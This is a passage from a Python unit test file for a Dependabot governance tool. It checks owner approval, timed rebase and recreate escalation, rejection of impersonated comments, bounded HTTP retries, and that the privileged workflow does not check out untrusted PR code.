        self.assertTrue(has_exact_owner_approval(owner, pull["number"], head, CONFIG))
        ensure_owner_review_and_approval(owner, assessment, CONFIG)
        self.assertEqual(len(owner.comments), 1)
        self.assertEqual(len(owner.reviews), 1)

        stale = Assessment(
            pull=pull,
            base_sha="c" * 40,
            files=assessment.files,
            ecosystem=assessment.ecosystem,
            provenance={
                "eligible": False,
                "reasons": ["PR is not rebased directly on the current base branch head"],
                "commit": commit,
            },
            metadata=assessment.metadata,
            semantic=assessment.semantic,
            qualification=assessment.qualification,
        )
        self.assertTrue(request_dependabot_refresh(owner, stale, CONFIG))
        self.assertIn("@dependabot rebase", owner.comments[-1]["body"])
        before = len(owner.comments)
        self.assertTrue(request_dependabot_refresh(owner, stale, CONFIG))
        self.assertEqual(len(owner.comments), before)

        # An authentic signed source whose rebase was ignored must progress to
        # native recreate at the exact lease boundary, never earlier or twice.
        clock = datetime(2026, 11, 17, 0, tzinfo=timezone.utc)
        lease = timedelta(minutes=CONFIG["nativeRefreshEscalationMinutes"])
        issued_owner = OwnerApi(CONFIG["ownerApprovalLogin"], CONFIG["ownerApprovalUserId"])
        self.assertTrue(request_dependabot_refresh(issued_owner, stale, CONFIG, observed_at=clock))
        self.assertTrue(issued_owner.comments[0]["body"].startswith("@dependabot rebase\n"))
        issued_owner.comments[0]["created_at"] = clock.isoformat()
        request_dependabot_refresh(
            issued_owner, stale, CONFIG,
            observed_at=clock + lease - timedelta(microseconds=1),
        )
        self.assertEqual(len(issued_owner.comments), 1)
        request_dependabot_refresh(issued_owner, stale, CONFIG, observed_at=clock + lease)
        self.assertEqual(len(issued_owner.comments), 2)
        self.assertTrue(issued_owner.comments[1]["body"].startswith("@dependabot recreate\n"))
        self.assertIn(head, issued_owner.comments[1]["body"])
        self.assertIn(stale.base_sha, issued_owner.comments[1]["body"])
        request_dependabot_refresh(issued_owner, stale, CONFIG, observed_at=clock + timedelta(days=1))
        self.assertEqual(len(issued_owner.comments), 2)
        previous_head = stale.pull["head"]["sha"]
        stale.pull["head"]["sha"] = "d" * 40
        request_dependabot_refresh(issued_owner, stale, CONFIG, observed_at=clock + lease)
        self.assertEqual(len(issued_owner.comments), 3)
        self.assertTrue(issued_owner.comments[-1]["body"].startswith("@dependabot rebase\n"))
        stale.pull["head"]["sha"] = previous_head
        for bad_stamp in ("not-a-time", "2100-01-01T00:00:00Z"):
            withheld = OwnerApi(CONFIG["ownerApprovalLogin"], CONFIG["ownerApprovalUserId"])
            request_dependabot_refresh(withheld, stale, CONFIG, observed_at=clock)
            withheld.comments[0]["created_at"] = bad_stamp
            request_dependabot_refresh(withheld, stale, CONFIG, observed_at=clock + lease)
            self.assertEqual(len(withheld.comments), 1)
        impersonator = OwnerApi(CONFIG["ownerApprovalLogin"], CONFIG["ownerApprovalUserId"])
        impersonator.comments.append({
            "body": issued_owner.comments[0]["body"],
            "created_at": clock.isoformat(),
            "user": {"login": "attacker", "id": 123},
        })
        request_dependabot_refresh(impersonator, stale, CONFIG, observed_at=clock + lease)
        self.assertEqual(len(impersonator.comments), 2)
        self.assertTrue(impersonator.comments[-1]["body"].startswith("@dependabot rebase\n"))
        with self.assertRaises(GovernanceError):
            request_dependabot_refresh(issued_owner, stale, CONFIG, observed_at=datetime(2026, 11, 17, 0))
        invalid = Assessment(
            pull=stale.pull, base_sha=stale.base_sha, files=stale.files,
            ecosystem=stale.ecosystem,
            provenance={"eligible": False, "reasons": [
                "PR is not rebased directly on the current base branch head",
                "invalid bot signature",
            ]},
            metadata=stale.metadata, semantic=stale.semantic,
            qualification=stale.qualification,
        )
        self.assertFalse(request_dependabot_refresh(issued_owner, invalid, CONFIG, observed_at=clock))

        with self.assertRaises(GovernanceError):
            ensure_owner_review_and_approval(
                OwnerApi("github-actions[bot]", 41898282), assessment, CONFIG
            )

    def test_base_convergence_revisits_earlier_pr_after_later_merge(self) -> None:
        open_pulls = [{"number": 1}, {"number": 2}]
        visits: list[int] = []

        def list_pulls() -> list[dict]:
            return [dict(item) for item in open_pulls]

        def processor(pull: dict) -> dict:
            visits.append(pull["number"])
            if pull["number"] == 2:
                open_pulls[:] = [item for item in open_pulls if item["number"] != 2]
                return {"merged": True}
            return {"merged": False}

        results, failures, passes = reconcile_with_base_convergence(list_pulls, processor)
        self.assertEqual(visits, [1, 2, 1])
        self.assertEqual(passes, 2)
        self.assertEqual(failures, [])
        self.assertEqual([(n, p) for n, _, p in results], [(1, 1), (2, 1), (1, 2)])

    def test_privileged_workflow_never_checks_out_dependabot_head(self) -> None:
        workflow = (
            ROOT / ".github" / "workflows" / "dependency-governance.yml"
        ).read_text(encoding="utf-8")
        self.assertNotRegex(workflow, r"(?m)^  pull_request_target:\s*$")
        self.assertIn("workflow_run:", workflow)
        self.assertIn("push:", workflow)
        self.assertIn("schedule:", workflow)
        self.assertIn("DEPENDABOT_OWNER_TOKEN", workflow)
        self.assertIn("ref: ${{ github.event.repository.default_branch }}", workflow)
        self.assertIn("persist-credentials: false", workflow)
        self.assertNotRegex(workflow, r"ref:\s*\$\{\{\s*github\.event\.pull_request\.head")
        self.assertNotRegex(workflow, r"ref:\s*\$\{\{\s*github\.event\.workflow_run\.head_sha")
        self.assertIn("github.event.pull_request.head.ref || 'reconcile'", workflow)


class GovernanceGetRetryTests(unittest.TestCase):
    def setUp(self) -> None:
        self.api = GitHubApi("fixture-token", "portyu9/qa-automation-java-restassured", 2)

    @staticmethod
    def server_error(status: int) -> urllib.error.HTTPError:
        return urllib.error.HTTPError(
            "https://api.github.com/user",
            status,
            "fixture",
            {},
            io.BytesIO(b"fixture server error"),
        )

    def test_transient_get_recovers_with_exact_bearer_identity(self) -> None:
        for status in (500, 502, 503, 504):
            with (
                self.subTest(status=status),
                patch(
                    "dependency_governance.urllib.request.urlopen",
                    side_effect=[self.server_error(status), io.BytesIO(b'{"login":"owner"}')],
                ) as urlopen,
                patch("dependency_governance.time.sleep") as sleep,
            ):
                result = self.api.get("https://api.github.com/user")
                self.assertEqual(result, {"login": "owner"})
                self.assertEqual(urlopen.call_count, 2)
                self.assertEqual(sleep.call_count, 1)
                self.assertEqual(sleep.call_args.args[0], 0.25)
                request = urlopen.call_args.args[0]
                self.assertEqual(request.get_method(), "GET")
                self.assertEqual(request.get_header("Authorization"), "Bearer fixture-token")

    def test_exhausted_get_is_bounded_and_fails_closed(self) -> None:
        with (
            patch(
                "dependency_governance.urllib.request.urlopen",
                side_effect=[self.server_error(500) for _ in range(3)],
            ) as urlopen,
            patch("dependency_governance.time.sleep") as sleep,
            self.assertRaisesRegex(GovernanceError, r"failed \(500\)"),
        ):
            self.api.get("/pulls/17")
        self.assertEqual(urlopen.call_count, 3)
        self.assertEqual([c.args[0] for c in sleep.call_args_list], [0.25, 0.5])

    def test_policy_and_rate_limit_get_errors_never_retry(self) -> None:
        for status in (400, 401, 403, 404, 409, 422, 429):
            with (
                self.subTest(status=status),
                patch(
                    "dependency_governance.urllib.request.urlopen",
                    side_effect=self.server_error(status),
                ) as urlopen,
                patch("dependency_governance.time.sleep") as sleep,
                self.assertRaises(GovernanceError),
            ):
                self.api.get("/pulls/17")
            self.assertEqual(urlopen.call_count, 1)
            sleep.assert_not_called()

    def test_post_patch_and_put_never_replay_even_on_http_500(self) -> None:
        for method in ("POST", "PATCH", "PUT"):
            with (
                self.subTest(method=method),
                patch(
                    "dependency_governance.urllib.request.urlopen",
                    side_effect=self.server_error(500),
                ) as urlopen,
                patch("dependency_governance.time.sleep") as sleep,
                self.assertRaises(GovernanceError),
            ):
                self.api.request(method, "/pulls/17", {"event": "APPROVE"})
            self.assertEqual(urlopen.call_count, 1)
            self.assertEqual(urlopen.call_args.args[0].get_method(), method)
            sleep.assert_not_called()



class ProtectedGovernanceRefTests(unittest.TestCase):
    def test_privileged_manual_dispatch_ref_is_protected_default_branch(self) -> None:
        workflow = (Path(__file__).resolve().parents[1] / "workflows" / "dependency-governance.yml").read_text(
            encoding="utf-8"
        )
        self.assertEqual(
            workflow.split("\n  govern:\n", 1)[1].split("    runs-on:", 1)[0].strip(),
            "\n".join(
                (
                    "name: govern-dependabot",
                    "    if: >-",
                    "      github.event_name != 'pull_request' &&",
                    "      github.ref == 'refs/heads/main' &&",
                    "      github.event.repository.default_branch == 'main'",
                )
            ),
        )



class NativeRefreshHeadLeaseTests(unittest.TestCase):
    class Owner:
        def __init__(self, clock: datetime) -> None:
            self.identity = {"login": CONFIG["ownerApprovalLogin"], "id": CONFIG["ownerApprovalUserId"]}
            self.clock = clock
            self.comments = []

        def get(self, path: str):
            if path != "https://api.github.com/user":
                raise AssertionError(path)
            return self.identity

        def paginate(self, path: str):
            if not path.endswith("/comments"):
                raise AssertionError(path)
            return self.comments

        def post(self, path: str, payload: dict):
            if not path.endswith("/comments"):
                raise AssertionError(path)
            self.comments.append({"body": payload["body"], "user": dict(self.identity), "created_at": self.clock.isoformat()})
            return {}

    def setUp(self) -> None:
        self.clock = datetime(2026, 12, 18, 10, tzinfo=timezone.utc)
        self.lease = timedelta(minutes=CONFIG["nativeRefreshEscalationMinutes"])
        self.owner = self.Owner(self.clock)

    def request(self, elapsed: timedelta, *, base: str = "b" * 40, head: str = "a" * 40) -> None:
        assessment = Assessment(
            pull={"number": 1, "head": {"sha": head}}, base_sha=base,
            files=[], ecosystem="docker",
            provenance={"eligible": False, "reasons": ["PR is not rebased directly on the current base branch head"]},
            metadata={}, semantic={}, qualification=None,
        )
        self.owner.clock = self.clock + elapsed
        self.assertTrue(request_dependabot_refresh(self.owner, assessment, CONFIG, observed_at=self.owner.clock))

    def test_main_advance_cannot_restart_unchanged_head_lease(self) -> None:
        self.request(timedelta())
        self.request(self.lease - timedelta(microseconds=1), base="c" * 40)
        self.assertEqual(len(self.owner.comments), 1)
        self.request(self.lease, base="d" * 40)
        self.assertEqual(len(self.owner.comments), 2)
        self.assertTrue(self.owner.comments[-1]["body"].startswith("@dependabot recreate\n"))
        self.assertIn(":" + "d" * 40 + ":recreate -->", self.owner.comments[-1]["body"])

    def test_legacy_requests_on_multiple_bases_use_earliest_trusted_time(self) -> None:
        self.request(timedelta())
        earlier = self.owner.comments[0]
        later = {**earlier, "body": earlier["body"].replace("b" * 40, "c" * 40), "created_at": (self.clock + self.lease / 2).isoformat()}
        self.owner.comments.append(later)
        self.request(self.lease, base="d" * 40)
        self.assertEqual(len(self.owner.comments), 3)
        self.assertTrue(self.owner.comments[-1]["body"].startswith("@dependabot recreate\n"))

    def test_recreate_is_idempotent_across_all_future_bases(self) -> None:
        self.request(timedelta())
        self.request(self.lease, base="c" * 40)
        self.request(self.lease * 2, base="d" * 40)
        self.assertEqual(len(self.owner.comments), 2)

    def test_new_signed_head_gets_its_own_initial_rebase(self) -> None:
        self.request(timedelta())
        self.request(self.lease, base="c" * 40)
        self.request(self.lease * 2, base="d" * 40, head="e" * 40)
        self.assertEqual(len(self.owner.comments), 3)
        self.assertTrue(self.owner.comments[-1]["body"].startswith("@dependabot rebase\n"))

    def test_invalid_future_or_naive_legacy_time_never_escalates(self) -> None:
        for stamp in (None, "bad", "2100-01-01T00:00:00Z", "2026-12-18T10:00:00"):
            with self.subTest(stamp=stamp):
                self.owner = self.Owner(self.clock)
                self.request(timedelta())
                self.owner.comments[0]["created_at"] = stamp
                self.request(self.lease, base="c" * 40)
                self.assertEqual(len(self.owner.comments), 1)

    def test_untrusted_legacy_comment_does_not_supply_lease_authority(self) -> None:
        for mutation in ("actor", "app"):
            self.owner = self.Owner(self.clock)
            self.request(timedelta())
            if mutation == "actor":
                self.owner.comments[0]["user"] = {"login": "attacker", "id": 1}
            else:
                self.owner.comments[0]["performed_via_github_app"] = {"id": 1}
            self.request(self.lease, base="c" * 40)
            self.assertEqual(len(self.owner.comments), 2)
            self.assertTrue(self.owner.comments[-1]["body"].startswith("@dependabot rebase\n"))

    def test_duplicate_same_base_and_ambiguous_markers_fail_closed(self) -> None:
        for mutation in ("duplicate", "two-markers", "wrong-command"):
            self.owner = self.Owner(self.clock)
            self.request(timedelta())
            if mutation == "duplicate":
                self.owner.comments.append(dict(self.owner.comments[0]))
            elif mutation == "two-markers":
                body = self.owner.comments[0]["body"]
                self.owner.comments[0]["body"] += "\n" + next(line for line in body.splitlines() if line.startswith("<!--"))
            else:
                self.owner.comments[0]["body"] = self.owner.comments[0]["body"].replace("@dependabot rebase", "@dependabot recreate")
            with self.assertRaises(GovernanceError):
                self.request(self.lease, base="c" * 40)


if __name__ == "__main__":
    unittest.main(verbosity=2)
